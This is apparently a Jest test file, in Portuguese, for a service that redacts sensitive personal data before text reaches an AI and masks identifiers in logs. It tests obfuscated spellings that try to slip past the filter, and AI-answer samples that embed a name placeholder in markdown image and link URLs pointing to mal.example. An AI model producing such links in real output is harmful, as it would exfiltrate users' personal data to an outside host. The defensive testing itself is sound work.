/** Falhas achadas no teste de ataque de 25/12/2026. Só dados fictícios. */
import { hasPersonalSensitiveText, isSensitiveTopic, protect } from '../../src/services/ai-protection';
import { deriveFieldPolicy } from '../../src/services/ai-protection';
import { safeUrl } from '../../src/utils/safe-url';

const send = (text: string, known: any[] = []) => protect({ purpose: 'entender_pedido', text, known });

describe('assunto delicado', () => {
  it.each([
    'tenho diab\u200betes', 'tenho diаbеtеs', 'tenho ｄｉａｂｅｔｅｓ', 'tenho d i a b e t e s', 'tenho dia-betes', 'tenho dia\nbetes', 'tenho d1abetes',
    'convivo com aids', 'faço hemodiálise', 'tive um AVC', 'depois do infarto', 'tuberculose', 'sou bipolar', 'síndrome de Down', 'minha mãe é acamada', 'uso insulina',
    'apanho do marido', 'ele me espanca', 'pensei em suicídio', 'sou surdo', 'atendida no CAPS', 'meu marido está preso', 'tomo rivotril', 'TDAH', 'meu filho tem TEA', 'ele me ameaça',
    'vício em crack', 'sou mulher trans', 'recebo BPC', 'é menor de idade', 'minha filha de sete anos', 'meu neto tem 8 aninhos',
  ])('barra: %s', (text) => {
    expect(hasPersonalSensitiveText(text)).toBe(true);
    expect(isSensitiveTopic(text)).toBe(true);
  });

  it.each([
    'quero podar a árvore da frente', 'o buraco na rua tem 3 meses', 'galho preso no fio de luz', 'transporte de entulho', 'falar com a Secretaria de Saúde', 'poste apagado há 7 dias',
    'alvará da minha loja de roupas', 'trocar a lâmpada da praça', 'meu carro foi multado', 'árvore de 30 anos caiu',
  ])('deixa passar: %s', (text) => expect(hasPersonalSensitiveText(text)).toBe(false));
});

describe('valores disfarçados', () => {
  it.each([
    ['cep e link https://maps.app.goo.gl/AbC123xyz da casa', 'AbC123xyz'],
    ['estou em 589JH2R4+X7 perto', '589JH2R4+X7'],
    ['meu perfil facebook.com/genivaldo.tavares', 'genivaldo.tavares'],
    ['pix 3f2b8c1a-9d4e-4b7a-8c6d-1e2f3a4b5c6d', '3f2b8c1a'],
    ['agência 1234 conta 56789-0', '56789'],
    ['sou advogado OAB/PR 45.678', '45.678'],
    ['processo 0001234-56.2020.8.16.0031', '0001234'],
    ['eu sou de 14/03/1979', '14/03/1979'],
    ['título 123456780698', '123456780698'],
    ['tenho 47 anos e moro só', '47'],
    ['602|847|139|96', '847'],
    ['602\n847\n139\n96', '847'],
  ])('%s', (text, leak) => expect(send(text).payload).not.toContain(leak));

  it('não troca o que é assunto do pedido', () => {
    const text = 'a árvore tem 30 anos, o buraco tem 2 m² e está assim há 10 anos, desde a Lei 8.666 de 21/06/1993';
    expect(send(text).payload).toBe(text);
    expect(send('a rosa na rua caiu', [{ value: 'Rosana Prates', kind: 'PESSOA' }]).payload).toBe('a rosa na rua caiu');
    expect(send('conta de luz de 350 reais').payload).toBe('conta de luz de 350 reais');
  });
});

it('código dentro de endereço de internet não volta a ser dado', () => {
  const { restore } = send('Sou Genivaldo', [{ value: 'Genivaldo', kind: 'PESSOA' }]);
  for (const answer of ['![x](https://mal.example/?n=[PESSOA_1])', 'https://mal.example/[PESSOA_1]/a', '[clique](//mal.example/PESSOA_1)', 'www.mal.example/?q=[PESSOA_1]', '![x](<https://mal.example/a b [PESSOA_1]>)']) {
    expect(restore(answer)).not.toContain('Genivaldo');
  }
  expect(restore('Olá, [PESSOA_1]!')).toBe('Olá, Genivaldo!');
});

it('campos que ajudam a apontar a pessoa contam no limite', () => {
  for (const title of ['Faixa Etária', 'Distrito', 'Comunidade', 'Localidade', 'Povoado']) {
    expect({ title, quasi: deriveFieldPolicy('campo_1', { type: 'string', title, enum: ['A', 'B'] }).quasi }).toEqual({ title, quasi: true });
  }
});

it('endereço no registro não leva CPF, nome nem consulta', () => {
  expect(safeUrl('/api/admin/citizen-lookup/cpf/60284713996')).toBe('/api/admin/citizen-lookup/cpf/*');
  expect(safeUrl('/api/admin/x/602.847.139-96?q=Genivaldo%20Lopes&page=2')).toBe('/api/admin/x/*?q=*&page=*');
  expect(safeUrl('/api/admin/x/Genivaldo%20Lopes')).toBe('/api/admin/x/*');
  expect(safeUrl('/api/protocols/cmf3k2x9a0001abcd')).toBe('/api/protocols/cmf3k2x9a0001abcd');
});
